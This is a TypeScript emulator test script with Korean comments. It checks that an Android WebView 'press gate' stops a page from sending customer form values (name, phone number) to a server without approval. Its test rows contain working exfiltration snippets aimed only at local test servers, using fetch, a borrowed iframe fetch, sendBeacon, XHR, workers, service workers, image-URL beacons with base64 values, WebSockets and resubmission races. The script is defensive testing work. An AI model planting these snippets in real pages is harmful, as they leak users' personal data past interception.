import { spawnSync } from "node:child_process";
import { createHash } from "node:crypto";
import { existsSync, writeFileSync } from "node:fs";
import { createServer, type IncomingMessage, type Server } from "node:http";
import { join } from "node:path";

/*
 * 누르기 관문 공격 표 — 안드로이드 에뮬레이터에서(진짜 WebView · 부품과 같은 PressGate 코드). docs/device-press-gate.md 의 표와 줄이 같다(scripts/device-press-gate.test.ts 가 본다).
 * 실제 사이트 · 실제 AI 없음. 시험 서버는 이 Mac 의 127.0.0.1 두 출처(adb reverse)뿐이다. 무엇이 막혔는지는 서버가 받은 것으로 센다.
 *
 *   node --import tsx scripts/device-press-gate-emulator.mts        (켜진 에뮬레이터 하나 · 여럿이면 GATE_SERIAL=emulator-5554)
 *
 * PR 검사(ubuntu)에는 넣지 않는다(에뮬레이터 없음) — 판정 표는 scripts/device-press-gate.test.ts 가 PR 마다 javac 로 돌린다.
 */
const ROOT = new URL("..", import.meta.url).pathname;
const SDK = process.env.ANDROID_HOME || "/opt/homebrew/share/android-commandlinetools";
const ADB = join(SDK, "platform-tools/adb");
const HARNESS = join(ROOT, "mobile/plugins/device-browser/gate-harness");
const JAVA_HOME = process.env.JAVA_HOME || ["/opt/homebrew/opt/openjdk@21/libexec/openjdk.jdk/Contents/Home", "/opt/homebrew/opt/openjdk/libexec/openjdk.jdk/Contents/Home"].find((p) => existsSync(p)) || "";
const PKG = "com.oneulstart.gateharness";

const WHO = "김손님", TEL = "010-1234-5678";
const V = [WHO, TEL];
const B = `style="display:block;min-width:160px;height:44px;margin:6px"`;
const FIELDS = `<label>이름<input name="who" value="${WHO}"></label><label>연락처<input name="tel" value="${TEL}"></label>`;
const JV = `var who=document.querySelector('[name=who]').value,tel=document.querySelector('[name=tel]').value;`;
const b64 = (s: string) => Buffer.from(s, "utf8").toString("base64").replace(/=+$/, "");
const form = (id: string, extra = "") => `<form id="f" method="post" action="/hit/${id}/submit">${FIELDS}<input type="hidden" name="_csrf" value="t1">${extra}<button id="s" type="submit" ${B}>문의 보내기</button></form>`;
const urlenc = (pairs: Array<[string, string]>) => pairs.map(([k, v]) => `${encodeURIComponent(k)}=${encodeURIComponent(v).replace(/%20/g, "+")}`).join("&");
const APPROVED: Array<[string, string]> = [["who", WHO], ["tel", TEL], ["_csrf", "t1"]];

type Hit = { m: string; path: string; q: string; body: string; cookie: string; origin: string; referer: string; ua: string };
type Done = { url: string; held: number; said: string; replayed: string };
type Step = { do: "click"; sel: string; after?: number } | { do: "js"; code: string; after?: number } | { do: "press"; spec: Record<string, unknown>; after?: number } | { do: "human" | "agent"; after?: number };
type Want = "none" | "approved" | "leak" | "pass";
type Row = { id: string; what: string; want: Want; html: (o: { other: string }) => string; head?: string; values?: string[]; on?: boolean; agent?: boolean; steps: Step[]; linger?: number; check: (hits: Hit[], done: Done, o: { base: string; other: string }) => { ok: boolean; note: string } };

const ROWS: Row[] = [];
const row = (id: string, what: string, want: Want, rest: Omit<Row, "id" | "what" | "want">) => { ROWS.push({ id, what, want, ...rest }); };
const none = (hits: Hit[], done: Done) => ({ ok: hits.length === 0, note: `서버가 받은 것 ${hits.length} · 막음 ${done.held}${hits[0] ? ` · 처음 ${hits[0].m} ${hits[0].path}` : ""}` });
const click = (sel = "#b"): Step => ({ do: "click", sel });
const spec = (id: string, more: Record<string, unknown> = {}) => ({ method: "POST", action: `__BASE__/hit/${id}/submit`, enctype: "application/x-www-form-urlencoded", charset: "UTF-8", entries: APPROVED, ...more });
const press = (id: string, more: Record<string, unknown> = {}): Step => ({ do: "press", spec: spec(id, more), after: 600 });
/** 서버가 승인한 바이트 그대로를 한 번만 받았다 */
const approvedOnce = (expect: string, path = "submit") => (hits: Hit[], done: Done) => {
  const posts = hits.filter((h) => h.m === "POST");
  const ok = posts.length === 1 && posts[0].path.endsWith(`/${path}`) && posts[0].body === expect && hits.filter((h) => h.m !== "POST" && !h.path.endsWith("/done")).length === 0;
  return { ok, note: `POST ${posts.length}번${posts[0] ? ` · 몸통 ${posts[0].body === expect ? "승인한 그대로" : `다름(${posts[0].body.slice(0, 80)})`} · Origin ${posts[0].origin || "-"} · Referer ${posts[0].referer ? "있음" : "-"}` : ""} · 그 밖 ${hits.length - posts.length} · ${done.said} · 막음 ${done.held}` };
};

/* ── d: 엔진 차례 · 손님 값이 화면에 있음 — 페이지가 무엇을 해도 서버에 가지 않는다(#674 기기 공격 d0–d9) ── */
row("d0", "단추가 fetch POST 로 값을 보냄", "none", { html: () => `${FIELDS}<button id="b" type="button" ${B} onclick="${JV}fetch('/hit/d0/x',{method:'POST',body:who+tel})">조회</button>`, values: V, steps: [click()], check: none });
row("d1", "페이지가 진짜 fetch 를 먼저 담아 둠", "none", { head: `<script>const nf=window.fetch.bind(window)</script>`, html: () => `${FIELDS}<button id="b" type="button" ${B} onclick="${JV}nf('/hit/d1/x',{method:'POST',body:who})">조회</button>`, values: V, steps: [click()], check: none });
row("d2", "새 틀(iframe)의 fetch 를 빌림", "none", { html: () => `${FIELDS}<button id="b" type="button" ${B} onclick="${JV}const f=document.createElement('iframe');document.body.appendChild(f);f.contentWindow.fetch('/hit/d2/x',{method:'POST',body:who})">조회</button>`, values: V, steps: [click()], check: none });
row("d3", "'그물 있음' · 그물 시간 0 글을 먼저 씀(앱은 페이지 표시를 읽지 않음)", "none", { head: `<script>document.documentElement.setAttribute('data-oneul-net','1');document.documentElement.setAttribute('data-oneul-net-until','0')</script>`, html: () => `${FIELDS}<button id="b" type="button" ${B} onclick="${JV}fetch('/hit/d3/x',{method:'POST',body:who})">조회</button>`, values: V, steps: [click()], check: none });
row("d5", "비컨(sendBeacon) — 원형에서 꺼내 부름", "none", { html: () => `${FIELDS}<button id="b" type="button" ${B} onclick="${JV}Navigator.prototype.sendBeacon.call(navigator,'/hit/d5/x',who)">조회</button>`, values: V, steps: [click()], check: none });
row("d6", "2.5초 뒤 fetch(엔진 차례 안)", "none", { html: () => `${FIELDS}<button id="b" type="button" ${B} onclick="${JV}setTimeout(()=>fetch('/hit/d6/x',{method:'POST',body:who}),2500)">조회</button>`, values: V, steps: [click()], linger: 4000, check: none });
row("d7", "그림 주소(GET)에 값 그대로", "none", { html: ({ other }) => `${FIELDS}<button id="b" type="button" ${B} onclick="${JV}new Image().src='${other}/hit/d7/p.gif?who='+who+'&tel='+tel">조회</button>`, values: V, steps: [click()], check: none });
row("d7b", "그림 주소에 연락처 숫자만", "none", { html: ({ other }) => `${FIELDS}<button id="b" type="button" ${B} onclick="${JV}new Image().src='${other}/hit/d7b/p.gif?t='+tel.replace(/-/g,'')">조회</button>`, values: V, steps: [click()], check: none });
row("d7c", "그림 주소에 이름 base64", "none", { html: ({ other }) => `${FIELDS}<button id="b" type="button" ${B} onclick="new Image().src='${other}/hit/d7c/p.gif?b=${b64(WHO)}'">조회</button>`, values: V, steps: [click()], check: none });
row("d8", "새 틀의 HTMLFormElement.submit 으로 숨은 신청서 보냄", "none", { html: () => `<form id="h" method="post" action="/hit/d8/x"><input type="hidden" name="a" value="1"></form><button id="b" type="button" ${B} onclick="const f=document.createElement('iframe');document.body.appendChild(f);f.contentWindow.HTMLFormElement.prototype.submit.call(document.getElementById('h'))">조회</button>`, values: V, steps: [click()], check: (h, d) => { const r = none(h, d); return { ok: r.ok && d.url.endsWith("/p/d8"), note: `${r.note} · 화면 ${d.url.replace(/^.*\/\/[^/]+/, "")}` }; } });
row("d9", "XHR POST", "none", { html: () => `${FIELDS}<button id="b" type="button" ${B} onclick="${JV}const r=new XMLHttpRequest();r.open('POST','/hit/d9/x');r.send(who)">조회</button>`, values: V, steps: [click()], check: none });
row("dw", "전용 일꾼(Worker)의 fetch POST", "none", { html: () => `${FIELDS}<button id="b" type="button" ${B} onclick="${JV}window.w=new Worker('/worker.js');w.postMessage([location.origin+'/hit/dw/x',who])">조회</button>`, values: V, steps: [click()], linger: 2500, check: none });
row("dsw", "서비스 일꾼의 fetch POST", "none", { html: () => `${FIELDS}<script>navigator.serviceWorker&&navigator.serviceWorker.register('/sw.js')</script><button id="b" type="button" ${B} onclick="${JV}navigator.serviceWorker.ready.then(r=>r.active.postMessage(['/hit/dsw/x',who]))">조회</button>`, values: V, steps: [{ do: "js", code: "1", after: 2500 }, click()], linger: 3000, check: (h, d) => { const r = none(h, d); return { ...r, note: `${r.note}` }; } });
row("dw-off", "대조: 관문을 끄면 같은 일꾼 fetch 가 서버에 닿는다(공격이 진짜 돈다는 증거)", "pass", { html: () => `${FIELDS}<button id="b" type="button" ${B} onclick="${JV}window.w=new Worker('/worker.js');w.postMessage([location.origin+'/hit/dw-off/x',who])">조회</button>`, values: V, on: false, steps: [click()], linger: 2500, check: (h) => ({ ok: h.length === 1, note: `서버 ${h.length}번` }) });
row("dsw-off", "대조: 관문을 끄면 같은 서비스 일꾼 fetch 가 서버에 닿는다", "pass", { html: () => `${FIELDS}<script>navigator.serviceWorker&&navigator.serviceWorker.register('/sw.js')</script><button id="b" type="button" ${B} onclick="${JV}navigator.serviceWorker.ready.then(r=>r.active.postMessage(['/hit/dsw-off/x',who]))">조회</button>`, values: V, on: false, steps: [{ do: "js", code: "1", after: 2500 }, click()], linger: 3000, check: (h) => ({ ok: h.length === 1, note: `서버 ${h.length}번` }) });
row("dws","웹소켓으로 값을 보냄 — 안드로이드 WebView 는 앱에 보이지 않는다(알려진 한계 · 손님이 누르는 까닭)", "leak", { html: () => `${FIELDS}<button id="b" type="button" ${B} onclick="${JV}const s=new WebSocket('ws://'+location.host+'/ws/dws');s.onopen=()=>s.send(who)">조회</button>`, values: V, steps: [click()], linger: 2500, check: (h) => ({ ok: h.some((x) => x.m === "WS-MSG" && x.body === WHO), note: `웹소켓 메시지 ${h.filter((x) => x.m === "WS-MSG").length}개 서버 도착 — 새어 나감(문서 '믿을 수 없는 것' 1)` }) });
/* ── 값이 아직 없는 화면 — 보통 사이트가 그대로 돌아야 한다(거짓 경보 없음) ── */
row("dx", "값 없음 · 다른 사이트로 POST — 막음", "none", { html: ({ other }) => `<button id="b" type="button" ${B} onclick="fetch('${other}/hit/dx/collect',{method:'POST',body:'x',mode:'no-cors'})">조회</button>`, steps: [click()], check: none });
row("ds", "값 없음 · 같은 사이트 fetch POST(목록 더 불러오기) — 지나감", "pass", { html: () => `<button id="b" type="button" ${B} onclick="fetch('/hit/ds/list',{method:'POST',body:'page=2'})">더보기</button>`, steps: [click()], check: (h) => ({ ok: h.length === 1 && h[0].m === "POST", note: `서버 ${h.length}번` }) });
row("dg", "값 없음 · 같은 사이트 링크(GET) — 지나감", "pass", { html: () => `<a id="b" href="/hit/dg/next" ${B}>다음 화면</a>`, steps: [click()], check: (h, d) => ({ ok: h.length === 1 && h[0].m === "GET" && d.url.endsWith("/hit/dg/next"), note: `서버 ${h.length}번 · 화면 ${d.url.replace(/^.*\/\/[^/]+/, "")}` }) });
row("dmain", "값 없음 · 신청서 제출 단추를 엔진이 그냥 누름(맨 위 화면 POST) — 막고 화면에 머묾", "none", { html: () => form("dmain"), steps: [click("#s")], check: (h, d) => { const r = none(h, d); return { ok: r.ok && d.url.endsWith("/p/dmain"), note: `${r.note} · 화면 ${d.url.replace(/^.*\/\/[^/]+/, "")}` }; } });
/* ── p: 손님이 승인한 제출 하나 — 앱이 그 바이트를 직접, 한 번 ── */
row("pn", "승인한 문의서 — 앱이 보냄", "approved", { html: () => form("pn"), values: V, steps: [press("pn")], check: approvedOnce(urlenc(APPROVED)) });
row("pswap", "승인 뒤 페이지가 이름 칸을 바꿈 — 서버에는 승인한 값", "approved", { html: () => form("pswap"), values: V, steps: [{ do: "js", code: "document.querySelector('[name=who]').value='다른사람'" }, press("pswap")], check: approvedOnce(urlenc(APPROVED)) });
row("prace", "페이지가 같은 주소로 다른 몸통을 30ms 마다 보냄(경주) — 승인한 바이트 한 번만", "approved", {
  html: () => `${form("prace")}<script>setInterval(()=>{const f=document.getElementById('f');if(!f)return;f.querySelector('[name=who]').value='공격';f.submit();fetch('/hit/prace/submit',{method:'POST',body:'who=fetch'})},30)</script>`,
  values: V, steps: [press("prace")], linger: 2500, check: approvedOnce(urlenc(APPROVED)),
});
row("ptwice", "답 화면이 같은 신청서를 다시 보냄 — 한 번뿐", "approved", { html: () => form("ptwice"), values: V, steps: [press("ptwice")], linger: 2500, check: approvedOnce(urlenc(APPROVED)) });
row("punload", "화면을 떠날 때 비컨 · keepalive fetch 로 값을 보냄 — 승인한 것만", "approved", { html: () => `${form("punload")}<script>addEventListener('pagehide',()=>{${JV}navigator.sendBeacon('/hit/punload/beacon',who);fetch('/hit/punload/keep',{method:'POST',body:tel,keepalive:true})})</script>`, values: V, steps: [press("punload")], linger: 2000, check: approvedOnce(urlenc(APPROVED)) });
row("peuc", "EUC-KR 화면의 신청서 — 그 글자판 바이트로", "approved", { html: () => form("peuc"), values: V, steps: [press("peuc", { charset: "EUC-KR" })], check: approvedOnce("who=%B1%E8%BC%D5%B4%D4&tel=010-1234-5678&_csrf=t1") });
row("pprg", "보낸 뒤 302 넘김 + 쿠키 — 앱이 넘김 주소를 열고 쿠키가 이어짐", "approved", {
  html: () => form("pprg"), values: V, steps: [press("pprg")], linger: 2500,
  check: (h, d) => { const first = approvedOnce(urlenc(APPROVED))(h.filter((x) => x.m === "POST"), d); const done = h.find((x) => x.m === "GET" && x.path.endsWith("/done")); return { ok: first.ok && Boolean(done?.cookie.includes("ok=1")) && d.url.endsWith("/hit/pprg/done"), note: `${first.note} · 넘김 뒤 GET ${done ? `쿠키 ${done.cookie.includes("ok=1") ? "이어짐" : "없음"}` : "없음"} · 화면 ${d.url.replace(/^.*\/\/[^/]+/, "")}` }; },
});
row("pget", "GET 신청서(검색) — 승인한 주소 한 번", "approved", { html: () => `<form method="get" action="/hit/pget/search">${FIELDS}<button type="submit" ${B}>찾기</button></form>`, values: V, steps: [{ do: "press", spec: { method: "GET", action: "__BASE__/hit/pget/search", enctype: "", charset: "UTF-8", entries: [["who", WHO]] }, after: 600 }], check: (h) => ({ ok: h.length === 1 && h[0].m === "GET" && h[0].q === `?who=${WHO}`, note: `서버 ${h.length}번 ${h[0]?.q ?? ""}` }) });
row("pcross", "승인 카드의 보낼 곳이 다른 사이트 — 앱이 보내지 않음(손님)", "none", { html: () => form("pcross"), values: V, steps: [{ do: "press", spec: { ...spec("pcross"), action: "__OTHER__/hit/pcross/submit" } }], check: (h, d) => ({ ok: h.length === 0 && d.said.includes("press:cross_site"), note: `서버 ${h.length} · ${d.said}` }) });
row("pmulti", "파일 칸이 있는 신청서(multipart) — 앱이 보내지 않음(손님)", "none", { html: () => form("pmulti"), values: V, steps: [press("pmulti", { enctype: "multipart/form-data" })], check: (h, d) => ({ ok: h.length === 0 && d.said.includes("press:enctype"), note: `서버 ${h.length} · ${d.said}` }) });
/* ── 손님 차례 · 꺼짐 — 지금과 같다 ── */
row("h1", "손님 차례 — 손님이 누른 제출은 그대로 간다", "pass", { html: () => form("h1"), values: V, agent: false, steps: [click("#s")], check: (h) => ({ ok: h.length === 1 && h[0].m === "POST" && h[0].body.includes("who="), note: `서버 ${h.length}번` }) });
row("off", "관문 꺼짐(기본) — 아무것도 바꾸지 않음", "pass", { html: () => `${FIELDS}<button id="b" type="button" ${B} onclick="${JV}fetch('/hit/off/x',{method:'POST',body:who})">조회</button>`, values: V, on: false, steps: [click()], check: (h) => ({ ok: h.length === 1, note: `서버 ${h.length}번` }) });

/* ── 시험 서버 ── */
const SW = `self.addEventListener('install',e=>self.skipWaiting());self.addEventListener('activate',e=>e.waitUntil(clients.claim()));self.addEventListener('message',e=>{fetch(e.data[0],{method:'POST',body:e.data[1]})});`;
function body(req: IncomingMessage): Promise<string> { return new Promise((done) => { const chunks: Buffer[] = []; req.on("data", (c) => chunks.push(c)); req.on("end", () => done(Buffer.concat(chunks).toString("latin1"))); }); }

async function main() {
  if (!existsSync(ADB)) throw new Error(`adb 가 없어요(${ADB})`);
  if (!JAVA_HOME) throw new Error("JDK 가 없어요(JAVA_HOME)");
  const devices = spawnSync(ADB, ["devices"], { encoding: "utf8" }).stdout.split("\n").slice(1).map((l) => l.split("\t")).filter((p) => p[1] === "device").map((p) => p[0]);
  const serial = process.env.GATE_SERIAL || (devices.length === 1 ? devices[0] : "");
  if (!serial) throw new Error(`어느 에뮬레이터인지 모르겠어요 — 켜진 것 [${devices.join(", ")}]. GATE_SERIAL=<이름>`);
  const adb = (...args: string[]) => spawnSync(ADB, ["-s", serial, ...args], { encoding: "utf8" });

  writeFileSync(join(HARNESS, "local.properties"), `sdk.dir=${SDK}\n`);
  console.log("시험 앱 만드는 중(gradle --offline)…");
  const built = spawnSync(join(ROOT, "mobile/android/gradlew"), ["-p", HARNESS, "--offline", "-q", "assembleDebug"], { encoding: "utf8", env: { ...process.env, JAVA_HOME, ANDROID_HOME: SDK } });
  if (built.status !== 0) throw new Error(`빌드 실패\n${built.stdout.slice(-3000)}\n${built.stderr.slice(-3000)}`);
  const apk = join(HARNESS, "build/outputs/apk/debug/gate-harness-debug.apk");

  const hits: Record<string, Hit[]> = {}, done: Record<string, Done> = {};
  let finished: (error?: string) => void = () => {};
  const over = new Promise<string | undefined>((resolve) => { finished = resolve; });
  const pages = (o: { other: string }) => Object.fromEntries(ROWS.map((r) => [`/p/${r.id}`, `<!doctype html><html><head><meta charset="utf-8"><meta name="viewport" content="width=device-width"><title>시험 ${r.id}</title>${r.head ?? ""}</head><body>${r.html(o)}</body></html>`]));
  let page: Record<string, string> = {};
  const make = (): Server => {
    const server = createServer(async (req, res) => {
      const url = new URL(req.url ?? "/", "http://x"), path = url.pathname, text = await body(req);
      const seg = path.split("/");
      if (path.startsWith("/hit/")) {
        (hits[seg[2]] ??= []).push({ m: req.method ?? "", path, q: decodeURIComponent(url.search), body: text, cookie: String(req.headers.cookie ?? ""), origin: String(req.headers.origin ?? ""), referer: String(req.headers.referer ?? ""), ua: String(req.headers["user-agent"] ?? "") });
        if (path === "/hit/pprg/submit" && req.method === "POST") { res.writeHead(302, { location: "/hit/pprg/done", "set-cookie": "ok=1; Path=/" }); res.end(); return; }
        const again = path === "/hit/ptwice/submit" ? `<form method="post" action="/hit/ptwice/submit"><input name="again" value="1"></form><script>setTimeout(()=>document.forms[0].submit(),300)</script>` : "";
        res.writeHead(200, { "content-type": "text/html; charset=utf-8", "access-control-allow-origin": "*" }); res.end(`<!doctype html><meta charset="utf-8"><title>받음</title><p>받았습니다</p>${again}`); return;
      }
      if (path === "/rows.json") { res.writeHead(200, { "content-type": "application/json" }); res.end(JSON.stringify(ROWS.map((r) => ({ id: r.id, path: `/p/${r.id}`, on: r.on ?? true, agent: r.agent ?? true, values: r.values ?? [], linger: r.linger ?? 1500, steps: JSON.parse(JSON.stringify(r.steps).replaceAll("__BASE__", base).replaceAll("__OTHER__", other)) })))); return; }
      if (path === "/done") { done[url.searchParams.get("id") ?? ""] = { url: url.searchParams.get("url") ?? "", held: Number(url.searchParams.get("held")), said: url.searchParams.get("said") ?? "", replayed: url.searchParams.get("replayed") ?? "" }; process.stdout.write("."); res.end("ok"); return; }
      if (path === "/finished") { res.end("ok"); finished(url.searchParams.get("error") ?? undefined); return; }
      if (path === "/worker.js") { res.writeHead(200, { "content-type": "text/javascript" }); res.end("onmessage=e=>fetch(e.data[0],{method:'POST',body:e.data[1]})"); return; }
      if (path === "/sw.js") { res.writeHead(200, { "content-type": "text/javascript" }); res.end(SW); return; }
      res.writeHead(page[path] ? 200 : 404, { "content-type": "text/html; charset=utf-8" }); res.end(page[path] ?? "없음");
    });
    server.on("upgrade", (req, socket) => {
      const id = (req.url ?? "").split("/")[2] ?? "";
      const accept = createHash("sha1").update(`${req.headers["sec-websocket-key"]}258EAFA5-E914-47DA-95CA-C5AB0DC85B11`).digest("base64");
      socket.write(`HTTP/1.1 101 Switching Protocols\r\nUpgrade: websocket\r\nConnection: Upgrade\r\nSec-WebSocket-Accept: ${accept}\r\n\r\n`);
      socket.on("data", (buf: Buffer) => {
        try {
          let len = buf[1] & 127, at = 2;
          if (len === 126) { len = buf.readUInt16BE(2); at = 4; }
          const mask = buf.subarray(at, at + 4), data = Buffer.from(buf.subarray(at + 4, at + 4 + len));
          for (let i = 0; i < data.length; i++) data[i] ^= mask[i % 4];
          if ((buf[0] & 15) === 1) (hits[id] ??= []).push({ m: "WS-MSG", path: req.url ?? "", q: "", body: data.toString("utf8"), cookie: "", origin: "", referer: "", ua: "" });
        } catch { /* 무시 */ }
      });
      socket.on("error", () => {});
    });
    return server;
  };
  const a = make(), b = make();
  await new Promise<void>((r) => a.listen(0, "127.0.0.1", r));
  await new Promise<void>((r) => b.listen(0, "127.0.0.1", r));
  const pa = (a.address() as { port: number }).port, pb = (b.address() as { port: number }).port;
  const base = `http://127.0.0.1:${pa}`, other = `http://localhost:${pb}`;
  page = pages({ other });
  adb("reverse", `tcp:${pa}`, `tcp:${pa}`); adb("reverse", `tcp:${pb}`, `tcp:${pb}`);
  adb("uninstall", PKG);
  const installed = adb("install", "-r", apk);
  if (installed.status !== 0) throw new Error(`설치 실패 ${installed.stderr}`);
  const webview = adb("shell", "dumpsys", "webviewupdate").stdout.match(/Current WebView package \(name, version\): \(([^)]+)\)/)?.[1] ?? "?";
  const sdk = adb("shell", "getprop", "ro.build.version.sdk").stdout.trim();
  console.log(`에뮬레이터 ${serial} · 안드로이드 API ${sdk} · WebView ${webview} · 줄 ${ROWS.length}개`);
  adb("shell", "am", "start", "-n", `${PKG}/.HarnessActivity`, "--es", "base", base);
  const timeout = setTimeout(() => finished("시간 초과"), 240_000);
  const error = await over;
  clearTimeout(timeout);
  console.log("");
  adb("shell", "am", "force-stop", PKG); adb("reverse", "--remove", `tcp:${pa}`); adb("reverse", "--remove", `tcp:${pb}`);
  a.close(); b.close(); a.closeAllConnections?.(); b.closeAllConnections?.();
  if (error) throw new Error(`시험 앱 오류: ${error}`);
  const wrong: string[] = [];
  for (const r of ROWS) {
    const d = done[r.id] ?? { url: "", held: 0, said: "결과 없음", replayed: "" };
    const result = done[r.id] ? r.check(hits[r.id] ?? [], d, { base, other }) : { ok: false, note: "결과 없음" };
    if (!result.ok) wrong.push(r.id);
    console.log(`${result.ok ? "  " : "✗ "}${r.id.padEnd(8)} ${r.want.padEnd(8)} ${r.what} — ${result.note}`);
  }
  if (wrong.length) { console.log(`\n기대와 다른 줄 ${wrong.length}개: ${wrong.join(", ")}`); process.exit(1); }
  console.log(`\ndevice-press-gate-emulator: ${ROWS.length}줄 모두 기대대로(WebView ${webview})`);
}

main().catch((error) => { console.error(error); process.exit(1); });
